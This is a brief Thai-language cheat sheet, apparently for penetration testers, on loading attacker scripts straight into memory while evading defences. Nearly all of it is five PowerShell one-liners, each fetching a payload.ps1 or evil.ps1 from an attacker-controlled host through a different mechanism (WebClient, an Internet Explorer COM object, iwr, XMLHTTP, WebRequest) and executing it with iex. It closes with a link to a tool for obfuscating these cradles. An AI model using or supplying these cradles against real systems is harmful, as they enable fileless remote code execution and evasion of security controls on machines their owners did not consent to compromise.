#โหลดสคริปต์มารันแบบหลบเลี่ยง
### เป้าหมายคือเพื่อดึงสคริปต์จาก Attacker มารันทันทีบน memory 
มีหลายวิธีเพราะว่าใช้ของคนละอย่างและบางทีเครื่องเป้าหมายอาจไม่ได้บล็อคทุกอย่าง
```powershell
iex (New-Object Net.WebClient).DownloadString('https://webserver/payload.ps1')
```

```powershell
$ie=New-Object -ComObject InternetExplorer.Application;$ie.visible=$False;$ie.navigate('http://192.168.230.1/evil.ps1');sleep 5;$response=$ie.Document.body.innerHTML;$ie.quit();iex $response
```

```powershell
iex (iwr 'http://192.168.230.1/evil.ps1')
```

```powershell
$h=New-Object -ComObject Msxml2.XMLHTTP;$h.open('GET','http://192.168.230.1/evil.ps1',$false);$h.send();iex $h.responseText
```

```powershell
$wr = [System.NET.WebRequest]::Create("http://192.168.230.1/evil.ps1"); $r = $wr.GetResponse(); IEX ([System.IO.StreamReader]($r.GetResponseStream())).ReadToEnd()
```


### เครื่องมือ obfus 
https://github.com/danielbohannon/Invoke-CradleCrafter.git